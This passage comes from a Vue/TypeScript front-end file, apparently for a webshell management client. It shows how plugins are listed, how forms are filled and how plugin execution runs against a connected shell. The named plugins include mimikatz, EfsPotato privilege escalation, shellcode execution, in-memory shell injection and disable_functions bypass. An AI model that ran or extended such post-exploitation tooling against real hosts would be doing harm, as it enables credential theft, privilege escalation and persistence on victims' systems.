  const map = new Map<string, { title: string; icon: string; items: WebPluginMeta[] }>();
  for (const def of CATEGORY_ORDER) {
    map.set(def.key, { title: def.title, icon: def.icon, items: [] });
  }
  for (const p of webPlugins.value) {
    if (q && !`${p.name} ${p.id} ${p.description}`.toLowerCase().includes(q)) continue;
    const k = categoryKeyOf(p);
    map.get(k)!.items.push(p);
  }
  return Array.from(map.values()).filter((g) => g.items.length > 0);
});

const portScanRows = computed(() => {
  const raw = Array.isArray(result.value?.results) ? result.value?.results : result.value?.openPorts;
  return Array.isArray(raw) ? (raw as Array<Record<string, unknown>>) : [];
});

const displayedPortRows = computed(() => {
  if (!onlyOpenPorts.value) return portScanRows.value;
  return portScanRows.value.filter((r) => {
    if (r.open === true) return true;
    const st = String(r.status || '').trim().toUpperCase();
    return st.includes('OPEN') || st === '1';
  });
});

const lastElapsedMs = computed(() => {
  const v = result.value?.elapsedMs;
  return typeof v === 'number' ? v : null;
});

const consoleText = computed(() => {
  if (!result.value) return '';
  if (typeof result.value.output === 'string') return result.value.output;
  return JSON.stringify(result.value, null, 2);
});

onMounted(() => {
  window.addEventListener('gsl5:ws-event', onWsEvent);
  loadCatalog();
});

onUnmounted(() => {
  window.removeEventListener('gsl5:ws-event', onWsEvent);
  stopTaskTracking();
  syncAbortCtrl?.abort();
  syncAbortCtrl = null;
});

watch(() => props.shellId, () => {
  stopTaskTracking();
  syncAbortCtrl?.abort();
  syncAbortCtrl = null;
  running.value = false;
  loadCatalog();
});

function pluginFieldOptions(name: string): string[] {
  const f = activePlugin.value?.fields.find((x: PluginField) => x.name === name);
  return f?.options || [];
}

async function loadCatalog() {
  error.value = '';
  try {
    const cat = await apiRequest<{ webPlugins: WebPluginMeta[] }>(
      `/api/plugins/catalog?shellId=${encodeURIComponent(props.shellId)}`
    );
    webPlugins.value = cat.webPlugins || [];
    if (webPlugins.value.length > 0 && (!selectedId.value || !webPlugins.value.some((p) => p.id === selectedId.value))) {
      selectPlugin(webPlugins.value[0]);
    }
  } catch (e) {
    error.value = (e as Error).message;
  }
}

function selectPlugin(p: WebPluginMeta) {
  selectedId.value = p.id;
  activePlugin.value = p;
  error.value = '';
  result.value = null;
  evalTab.value = 'source';
  memTab.value = 'container';
  thTab.value = 'cmd';
  potatoTab.value = 'elevate';
  if (!userTouchedAsync.value) {
    runAsync.value = ['mimikatz', 'th_tools', 'potato_tool', 'sharpweb', 'oa_tools', 'oa_tools_cs', 'bypass_disable_functions', 'p_webshell_scan'].includes(p.id);
  }
  Object.keys(formValues).forEach((k) => delete formValues[k]);
  Object.keys(pickedFileNames).forEach((k) => delete pickedFileNames[k]);
  pendingFileReads.value = 0;
  for (const f of p.fields) {
    formValues[f.name] = f.defaultValue ?? (f.type === 'boolean' ? false : '');
  }
  if (p.id === 'memory_shell' && isCSharpPayload.value) {
    formValues.shellType = 'CSHARP_AES_BASE64_VirtualPathProvider';
  }
}

const pendingFileReads = ref(0);

const thPluginOptions = computed(() => {
  const opts = pluginFieldOptions('plugin');
  return thTab.value === 'cmd'
    ? opts.filter((x) => !x.includes('不使用插件') && x.toLowerCase() !== 'none')
    : opts;
});

function switchThTab(tab: 'cmd' | 'shellcode') {
  thTab.value = tab;
  formValues.action = tab === 'cmd' ? 'exec_cmd' : 'exec_shellcode';
  if (tab === 'cmd' && (String(formValues.plugin || '').includes('不使用插件') || String(formValues.plugin || '').toLowerCase() === 'none')) {
    formValues.plugin = 'EfsPotato';
  }
}

function clearPickedFile(fieldName: string) {
  formValues[fieldName] = '';
  delete pickedFileNames[fieldName];
}

function onPickFile(fieldName: string, ev: Event) {
  const input = ev.target as HTMLInputElement;
  const file = input.files?.[0];
  input.value = '';
  if (!file) return;
  pendingFileReads.value += 1;
  pickedFileNames[fieldName] = `${file.name} (${file.size} B)`;
  const reader = new FileReader();
  reader.onload = () => {
    try {
      const buf = new Uint8Array(reader.result as ArrayBuffer);
      let bin = '';
      for (let i = 0; i < buf.length; i += 8192) {
        bin += String.fromCharCode(...buf.subarray(i, i + 8192));
      }
      formValues[fieldName] = btoa(bin);
    } finally {
      pendingFileReads.value = Math.max(0, pendingFileReads.value - 1);
    }
  };
  reader.onerror = reader.onabort = () => {
    pendingFileReads.value = Math.max(0, pendingFileReads.value - 1);
    clearPickedFile(fieldName);
    error.value = `读取本地文件失败: ${file.name}`;
  };
  reader.readAsArrayBuffer(file);
}

async function execWith(overrides: Record<string, unknown>) {
  Object.assign(formValues, overrides);
  await execPlugin();
}

function stopTaskTracking() {
  if (taskPollTimer !== null) {
    window.clearInterval(taskPollTimer);
    taskPollTimer = null;
  }
  activeTaskId.value = '';
  activeTaskStatus.value = '';
  activeTaskProgress.value = 0;
  activeTaskMessage.value = '';
  activeTaskPluginId.value = '';
}

function applyTaskSnapshot(t: Record<string, unknown>) {
  const id = String(t.id || '');
  if (!id || id !== activeTaskId.value) return;
  const st = String(t.status || 'RUNNING').toUpperCase();
  activeTaskStatus.value = st;
  activeTaskProgress.value = Number(t.progress ?? 0);
  activeTaskMessage.value = String(t.message || '');
  if (t.result && typeof t.result === 'object' && activeTaskPluginId.value === selectedId.value) {
    result.value = t.result as Record<string, unknown>;
  }
  if (st === 'COMPLETED') {
    stopTaskTracking();
    running.value = false;
  } else if (st === 'FAILED' || st === 'CANCELLED') {
    const errText = String(t.error || t.message || (st === 'CANCELLED' ? '任务已取消' : '后台任务执行失败'));
    stopTaskTracking();
    running.value = false;
    error.value = errText;
  }
}

function onWsEvent(ev: Event) {
  const detail = (ev as CustomEvent<{ type?: string; data?: Record<string, unknown> }>).detail;
  if (!detail?.type || !detail.data) return;
  if (detail.type === 'task.progress' || detail.type === 'task.done') {
    applyTaskSnapshot(detail.data);
  }
}

async function pollActiveTaskOnce() {
  const tid = activeTaskId.value;
  if (!tid) return;
  try {
    const task = await apiRequest<Record<string, unknown>>(`/api/tasks/${encodeURIComponent(tid)}`);
    applyTaskSnapshot(task);
  } catch {
    // ignore transient poll errors; next interval or WS will update
  }
}

async function cancelExecution() {
  const tid = activeTaskId.value;
  if (tid) {
    try {
      await apiRequest(`/api/tasks/${encodeURIComponent(tid)}/cancel`, { method: 'POST' });
    } catch {
      // ignore
    }
    stopTaskTracking();
    running.value = false;
    error.value = '已取消后台任务';
    return;
  }
  syncAbortCtrl?.abort();
  syncAbortCtrl = null;
  running.value = false;
}

async function execPlugin() {
  if (!activePlugin.value || running.value) return;
  stopTaskTracking();
  syncAbortCtrl?.abort();
  syncAbortCtrl = new AbortController();
  running.value = true;
  error.value = '';
  const targetPluginId = activePlugin.value.id;
  try {
    const res = await apiRequest<Record<string, unknown>>(
      `/api/shells/${encodeURIComponent(props.shellId)}/plugins/${encodeURIComponent(targetPluginId)}/exec`,
      {
        method: 'POST',
        signal: syncAbortCtrl.signal,
        body: JSON.stringify({ ...formValues, async: runAsync.value })
      }
    );
    syncAbortCtrl = null;
    const isTaskObj =
      typeof res.id === 'string' &&
      typeof res.status === 'string' &&
      !('output' in res) &&
      !Array.isArray(res.results);
    if (isTaskObj) {
      activeTaskId.value = String(res.id);
      activeTaskPluginId.value = targetPluginId;
      activeTaskStatus.value = String(res.status || 'PENDING');
      activeTaskProgress.value = Number(res.progress ?? 0);
      activeTaskMessage.value = String(res.message || '后台任务已提交，等待执行...');
      result.value = { output: `[*] 后台任务已启动 (ID: ${res.id})\n[*] 状态: ${activeTaskStatus.value}\n[*] ${activeTaskMessage.value}` };
      taskPollTimer = window.setInterval(pollActiveTaskOnce, 1000);
      await pollActiveTaskOnce();
      return;
    }
    result.value = res;
    running.value = false;
  } catch (e) {
    syncAbortCtrl = null;
    running.value = false;
    error.value = (e as Error).message;
  }
}

function copyOutput() {
  if (consoleText.value) {
    navigator.clipboard?.writeText(consoleText.value).catch(() => {});
  }
}

function downloadScreenshot() {
  const b64 = typeof result.value?.imageBase64 === 'string' ? result.value.imageBase64 : '';
  if (!b64) return;
  const a = document.createElement('a');
  a.href = 'data:image/png;base64,' + b64;
  a.download = `screen_${Date.now()}.png`;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
}
</script>

<style scoped>
.pt-wrap {
  display: flex;
  height: 100%;
  min-height: 0;
  background: var(--bg-app);
}

.plugin-tree {
  width: 340px;
  flex-shrink: 0;
  border-right: 1px solid var(--border);
  background: var(--bg-panel);
  display: flex;
  flex-direction: column;
  overflow: hidden;
}

.tree-head {
  padding: 6px 10px;
  font-size: 12px;
  font-weight: 600;
  border-bottom: 1px solid var(--border);
  background: var(--bg-elevated);
}

.tree-search {
  padding: 6px 8px;
  border-bottom: 1px solid var(--border);
}

.tree-search input {
  width: 100%;
  font-size: 12px;
  padding: 4px 7px;
}

.tree-scroll {
  flex: 1;
  overflow: auto;
  padding: 4px 0;
}

.tree-cat-head {
  display: flex;
  align-items: center;
  gap: 6px;
  padding: 4px 10px;
  font-size: 12px;
  font-weight: 600;
  color: var(--text);
  user-select: none;
}

.cat-title { flex: 1; white-space: nowrap; }
.cat-count { font-size: 11px; color: var(--text-muted); font-weight: 400; }

.tree-leaves {
  display: flex;
  flex-direction: column;
}

.tree-leaf {
  display: flex;
  align-items: center;
  gap: 6px;
  width: 100%;
  justify-content: flex-start;
  text-align: left;
  border: none;
  border-radius: 0;
  background: transparent;
  padding: 4px 10px 4px 22px;
  font-size: 12px;
  font-weight: 400;
  transition: none;
}

.leaf-label {
  white-space: nowrap;
}

.tree-leaf:hover { background: var(--bg-hover); }
.tree-leaf.active,
.tree-leaf.active:hover {
  background: var(--gsl-sel-bg) !important;
  color: var(--gsl-sel-fg) !important;
  font-weight: 600;
}

.plugin-detail {
  flex: 1;
  min-width: 0;
  display: flex;
  flex-direction: column;
  background: var(--bg-panel);
  overflow: hidden;
}

.detail-head {
  display: flex;
  justify-content: space-between;
  align-items: center;
  gap: 12px;
  padding: 8px 12px;
  border-bottom: 1px solid var(--border);
  background: var(--bg-elevated);
}

.detail-title {
  display: flex;
  align-items: center;
  gap: 8px;
}

.detail-title h2 {
  margin: 0;
  font-size: 14px;
}

.detail-title p {
  margin: 2px 0 0;
  font-size: 12px;
  color: var(--text-muted);
}

.detail-form-panel {
  padding: 10px 12px;
  border-bottom: 1px solid var(--border);
  background: var(--bg-panel);
}

.compact-row {
  display: flex;
  align-items: center;
  gap: 8px;
  flex-wrap: wrap;
}

.pair-row {
  display: grid;
  grid-template-columns: repeat(2, minmax(0, 1fr));
  gap: 8px 12px;
}

.generic-grid {
  display: grid;
  grid-template-columns: repeat(2, minmax(0, 1fr));
  gap: 8px 12px;
}

.g-field {
  display: flex;
  flex-direction: column;
  gap: 3px;
  min-width: 0;
}

.g-field.full {
  grid-column: 1 / -1;
}

.g-field label {
  font-size: 12px;
  font-weight: 600;
  color: var(--text-muted);
}

.flex-1 { flex: 1; min-width: 0; }

.inline-lbl {
  display: inline-flex;
  align-items: center;
  gap: 6px;
  font-size: 12px;
  color: var(--text-muted);
}

.inline-chk,
.async-chk {
  display: inline-flex;
  align-items: center;
  gap: 5px;
  font-size: 12px;
  white-space: nowrap;
}

.preset-bar {
  display: flex;
  align-items: center;
  gap: 6px;
  flex-wrap: wrap;
  margin-top: 8px;
}

.hint-text {
  font-size: 11.5px;
  color: var(--text-muted);
}

.sub-tabs {
  display: flex;
  gap: 2px;
  margin-bottom: 8px;
  border-bottom: 1px solid var(--border);
}

.sub-tab {
  border: 1px solid transparent;
  border-bottom: none;
  border-radius: 4px 4px 0 0;
  padding: 4px 10px;
  font-size: 12px;
  background: transparent;
  color: var(--text-muted);
}

.sub-tab.active {
  background: var(--bg-elevated);
  color: var(--accent);
  border-color: var(--border);
  font-weight: 600;
}

.file-row {
  display: flex;
  align-items: center;
  gap: 8px;
}

.file-btn {
  display: inline-flex;
  align-items: center;
  padding: 4px 10px;
  border: 1px solid var(--border-strong);
  border-radius: 5px;
  background: var(--bg-elevated);
  cursor: pointer;
  font-size: 12px;
}

.console-pane {
  flex: 1;
  min-height: 200px;
  display: flex;
  flex-direction: column;
  overflow: hidden;
}

.console-head {
  display: flex;
  align-items: center;
  justify-content: space-between;
  padding: 5px 12px;
  background: var(--bg-elevated);
  border-bottom: 1px solid var(--border);
}

.img-preview-pane {
  flex: 1;
  overflow: auto;
  padding: 10px 12px;
  background: var(--gsl-log-bg, #0d1117);
  display: flex;
  align-items: flex-start;
  justify-content: flex-start;
}

.dark-console {
  flex: 1;
  margin: 0;
  padding: 10px 12px;
  background: var(--gsl-log-bg, #0d1117);
  color: var(--gsl-log-fg, #e6edf3);
  overflow: auto;
  font-size: 12.5px;
  line-height: 1.5;
  white-space: pre-wrap;
  word-break: break-all;
}

.req { color: var(--danger); }

.empty-msg {
  padding: 24px;
  text-align: center;
  color: var(--text-muted);
  font-size: 13px;
}
</style>
